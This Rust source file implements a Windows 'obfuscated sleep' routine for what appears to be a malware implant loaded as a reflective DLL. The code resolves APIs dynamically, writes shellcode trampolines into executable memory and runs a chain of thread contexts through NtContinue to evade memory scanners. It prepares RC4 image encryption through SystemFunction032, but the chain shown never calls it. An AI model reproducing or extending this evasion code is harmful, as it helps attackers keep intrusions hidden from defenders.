#![allow(unsafe_code)]

use std::ffi::c_void;
use std::time::Duration;

#[cfg(windows)]
use windows::Win32::{
    Foundation::{CloseHandle, HANDLE, BOOLEAN, INVALID_HANDLE_VALUE},
    System::{
        Diagnostics::Debug::CONTEXT,
        Threading::{WaitForSingleObject},
    },
};

#[cfg(windows)]
#[repr(C)]
struct USTRING {
    length: u32,
    maximum_length: u32,
    buffer: *mut u8,
}

#[cfg(windows)]
pub fn obfuscated_sleep(duration: Duration) {
    let sleep_time_ms = duration.as_millis() as u32;

    unsafe {
        let ntdll_base = dinvoke::get_module_base_address("ntdll.dll");
        let advapi32_base = dinvoke::get_module_base_address("advapi32.dll");
        let kernel32_base = dinvoke::get_module_base_address("kernel32.dll");
        
        let virtual_protect_addr = dinvoke::get_function_address(kernel32_base, "VirtualProtect");
        let set_event_addr = dinvoke::get_function_address(kernel32_base, "SetEvent");
        let wait_for_single_object_addr = dinvoke::get_function_address(kernel32_base, "WaitForSingleObject");
        
        // advapi32 might need to be loaded first if not present
        let mut advapi_base_ptr = advapi32_base;
        if advapi_base_ptr == 0 {
            let load_lib_addr: unsafe extern "system" fn(*const i8) -> isize = std::mem::transmute(dinvoke::get_function_address(kernel32_base, "LoadLibraryA"));
            let c_string = std::ffi::CString::new("advapi32.dll").unwrap();
            advapi_base_ptr = load_lib_addr(c_string.as_ptr()) as usize;
        }

        let system_function_032_addr = dinvoke::get_function_address(advapi_base_ptr, "SystemFunction032");
        let nt_continue_addr = dinvoke::get_function_address(ntdll_base, "NtContinue");
        let rtl_exit_user_thread_addr = dinvoke::get_function_address(ntdll_base, "RtlExitUserThread");

        let create_event_w: unsafe extern "system" fn(*mut c_void, BOOLEAN, BOOLEAN, *const u16) -> HANDLE = std::mem::transmute(dinvoke::get_function_address(kernel32_base, "CreateEventW"));
        let create_timer_queue: unsafe extern "system" fn() -> HANDLE = std::mem::transmute(dinvoke::get_function_address(kernel32_base, "CreateTimerQueue"));
        let get_module_handle_a: unsafe extern "system" fn(*const i8) -> HANDLE = std::mem::transmute(dinvoke::get_function_address(kernel32_base, "GetModuleHandleA"));

        // Use MANUAL RESET event (true) so ALL threads wake up when signaled
        let h_event = create_event_w(std::ptr::null_mut(), BOOLEAN(1), BOOLEAN(0), std::ptr::null());
        // Second event: signaled by Context 3 after the worker thread context is fully restored.
        // This replaces the fragile 500ms sleep with deterministic synchronization.
        let h_cleanup_event = create_event_w(std::ptr::null_mut(), BOOLEAN(1), BOOLEAN(0), std::ptr::null());
        let h_timer_queue = create_timer_queue();

        // Get payload base and size.
        // When running as a reflectively loaded DLL, use the stored DLL base address.
        // When running as a standalone EXE, fall back to GetModuleHandleA(NULL).
        let dll_base_stored = crate::client_main::DLL_BASE.load(std::sync::atomic::Ordering::Relaxed);
        let base = if dll_base_stored != 0 {
            dll_base_stored as *mut u8
        } else {
            get_module_handle_a(std::ptr::null()).0 as *mut u8
        };
        let e_lfanew = *(base.add(0x3C) as *const u32);
        let nt_headers = base.add(e_lfanew as usize);
        let size_of_image = *(nt_headers.add(0x50) as *const u32);
        // Make sure size_of_image is page aligned
        let size_of_image = (size_of_image + 0xFFF) & !0xFFF;

        // We need an event to wait on
        // ---------------------------------------------------------
        // Build the ROP Chains in the Context Structures
        // Now uses 4 contexts:
        //   0: WaitForSingleObject (sleep)
        //   1: SetEvent (wake main thread)
        //   2: Restore original worker context via NtContinue
        //   3: SetEvent (signal cleanup — tells main thread it's safe to free memory)
        struct ObfVars {
            contexts: [CONTEXT; 8],
            sleep_time_ms: u32,
            h_event: HANDLE,
            h_cleanup_event: HANDLE,
            wait_for_single_object_addr: u64,
            set_event_addr: u64,
            rtl_exit_user_thread_addr: u64,
            nt_continue_addr: u64,
            virtual_protect_addr: u64,
            system_function_032_addr: u64,
            trampoline_base: u64,
            restored: bool,
            base_addr: u64,
            size_of_image: u32,
            rc4_key: [u8; 16],
            data_str: USTRING,
            key_str: USTRING,
        }
        
        let layout = std::alloc::Layout::new::<ObfVars>();
        let obf_vars_ptr = std::alloc::alloc_zeroed(layout) as *mut ObfVars;
        let obf_vars = &mut *obf_vars_ptr;
        
        obf_vars.sleep_time_ms = sleep_time_ms;
        obf_vars.h_event = h_event;
        obf_vars.h_cleanup_event = h_cleanup_event;
        obf_vars.wait_for_single_object_addr = wait_for_single_object_addr as u64;
        obf_vars.set_event_addr = set_event_addr as u64;
        obf_vars.rtl_exit_user_thread_addr = rtl_exit_user_thread_addr as u64;
        obf_vars.nt_continue_addr = nt_continue_addr as u64;
        obf_vars.virtual_protect_addr = virtual_protect_addr as u64;
        obf_vars.system_function_032_addr = system_function_032_addr as u64;
        obf_vars.base_addr = base as u64;
        obf_vars.size_of_image = size_of_image;

        let tsc = core::arch::x86_64::_rdtsc();
        let tsc_bytes = tsc.to_le_bytes();
        for i in 0..8 {
            obf_vars.rc4_key[i] = tsc_bytes[i];
            obf_vars.rc4_key[i+8] = tsc_bytes[i].wrapping_add(0x5A);
        }

        obf_vars.data_str.length = size_of_image;
        obf_vars.data_str.maximum_length = size_of_image;
        obf_vars.data_str.buffer = base;

        obf_vars.key_str.length = 16;
        obf_vars.key_str.maximum_length = 16;
        obf_vars.key_str.buffer = obf_vars.rc4_key.as_mut_ptr();

        let shellcode_addr = windows::Win32::System::Memory::VirtualAlloc(
            None,
            0x1000,
            windows::Win32::System::Memory::MEM_COMMIT | windows::Win32::System::Memory::MEM_RESERVE,
            windows::Win32::System::Memory::PAGE_EXECUTE_READWRITE,
        );

        if shellcode_addr.is_null() {
            tracing::error!("obfuscated_sleep: VirtualAlloc for shellcode failed, falling back to plain sleep");
            std::alloc::dealloc(obf_vars_ptr as *mut u8, layout);
            let _ = CloseHandle(h_event);
            let _ = CloseHandle(h_cleanup_event);
            std::thread::sleep(duration);
            return;
        }

        obf_vars.trampoline_base = shellcode_addr as u64;

        // Build 3 trampolines (for contexts 1, 2, 3)
        let mut shellcode: Vec<u8> = vec![];
        for i in 1..=3 {
            shellcode.extend_from_slice(&[0x48, 0xB9]);
            let context_ptr = &mut obf_vars.contexts[i] as *mut _ as u64;
            shellcode.extend_from_slice(&context_ptr.to_le_bytes());
            shellcode.extend_from_slice(&[0x48, 0x31, 0xD2, 0x90, 0x90, 0x90, 0x90]); // mov rdx, 0
            shellcode.extend_from_slice(&[0x48, 0xB8]);
            shellcode.extend_from_slice(&(nt_continue_addr as u64).to_le_bytes());
            shellcode.extend_from_slice(&[0xFF, 0xE0]);
        }

        std::ptr::copy_nonoverlapping(shellcode.as_ptr(), shellcode_addr as *mut u8, shellcode.len());

        unsafe extern "system" fn timer_callback(param: *mut c_void, _timer_or_wait_fired: BOOLEAN) {
            unsafe {
            let obf_vars = &mut *(param as *mut ObfVars);

            let rtl_capture_context: unsafe extern "system" fn(*mut CONTEXT) = std::mem::transmute(
                windows::Win32::System::LibraryLoader::GetProcAddress(
                    windows::Win32::System::LibraryLoader::GetModuleHandleA(windows::core::s!("ntdll.dll")).unwrap(),
                    windows::core::s!("RtlCaptureContext")
                ).unwrap()
            );
            
            let mut original_context = std::mem::zeroed::<CONTEXT>();
            rtl_capture_context(&mut original_context);
            
            if obf_vars.restored {
                obf_vars.restored = false;
                return;
            }
            obf_vars.restored = true;
            
            for i in 0..4 {
                obf_vars.contexts[i] = original_context;
                obf_vars.contexts[i].ContextFlags = windows::Win32::System::Diagnostics::Debug::CONTEXT_FLAGS(0x10000b);

                let base_rsp = obf_vars.contexts[i].Rsp;
                let trampoline_base = obf_vars.trampoline_base;

                let mut safe_rsp = base_rsp - 0x1000 - (i as u64 * 0x200); 
                safe_rsp &= !0xF;
                let caller_rsp = safe_rsp - 0x20;
                let final_rsp = caller_rsp - 0x8;
                obf_vars.contexts[i].Rsp = final_rsp;
                
                *(obf_vars.contexts[i].Rsp as *mut u64) = trampoline_base + (i as u64 * 29);
            }

            // Context 0: WaitForSingleObject (Sleep)
            obf_vars.contexts[0].Rip = obf_vars.wait_for_single_object_addr;
            obf_vars.contexts[0].Rcx = 0xFFFFFFFFFFFFFFFF;
            obf_vars.contexts[0].Rdx = obf_vars.sleep_time_ms as u64;

            // Context 1: SetEvent (wake main thread — tells it sleep is done)
            obf_vars.contexts[1].Rip = obf_vars.set_event_addr;
            obf_vars.contexts[1].Rcx = obf_vars.h_event.0 as u64;

            // Context 2: Cleanly restore original thread pool worker context
            obf_vars.contexts[2] = original_context;

            // Context 3: SetEvent (signal cleanup — tells main thread the worker context
            // is fully restored and it is now safe to free shellcode + obf_vars memory)
            obf_vars.contexts[3].Rip = obf_vars.set_event_addr;
            obf_vars.contexts[3].Rcx = obf_vars.h_cleanup_event.0 as u64;
            
            // Kick off the ROP chain!
            let nt_continue: unsafe extern "system" fn(*mut CONTEXT, BOOLEAN) = std::mem::transmute(obf_vars.nt_continue_addr);
            nt_continue(&mut obf_vars.contexts[0], BOOLEAN(0));
            }
        }
        
        let flags = windows::Win32::System::Threading::WORKER_THREAD_FLAGS(0); // Standard worker thread
        
        let mut timer_handle = HANDLE(0);
        let timer_result = windows::Win32::System::Threading::CreateTimerQueueTimer(
            &mut timer_handle, 
            h_timer_queue, 
            Some(timer_callback), 
            Some(obf_vars_ptr as *const c_void), 
            100, 
            0, 
            flags
        );

        if timer_result.is_err() {
            tracing::error!("obfuscated_sleep: CreateTimerQueueTimer failed, falling back to plain sleep");
            let _ = windows::Win32::System::Memory::VirtualFree(shellcode_addr, 0, windows::Win32::System::Memory::MEM_RELEASE);
            std::alloc::dealloc(obf_vars_ptr as *mut u8, layout);
            let _ = CloseHandle(h_event);
            let _ = CloseHandle(h_cleanup_event);
            let _ = windows::Win32::System::Threading::DeleteTimerQueueEx(h_timer_queue, INVALID_HANDLE_VALUE);
            std::thread::sleep(duration);
            return;
        }
        
        WaitForSingleObject(h_event, windows::Win32::System::Threading::INFINITE);
        
        // Wait for Context 3 to signal that the worker thread context is fully restored.
        // This replaces the old fragile 500ms blind sleep with deterministic synchronization.
        // Use a 2-second safety timeout to prevent deadlock if something goes wrong.
        WaitForSingleObject(h_cleanup_event, 2000);

        let _ = windows::Win32::System::Threading::DeleteTimerQueueEx(h_timer_queue, INVALID_HANDLE_VALUE);
        let _ = CloseHandle(h_event);
        let _ = CloseHandle(h_cleanup_event);
        
        let _ = windows::Win32::System::Memory::VirtualFree(shellcode_addr, 0, windows::Win32::System::Memory::MEM_RELEASE);
        std::alloc::dealloc(obf_vars_ptr as *mut u8, layout);
    }
}

#[cfg(not(windows))]
pub fn obfuscated_sleep(duration: Duration) {
    std::thread::sleep(duration);
}
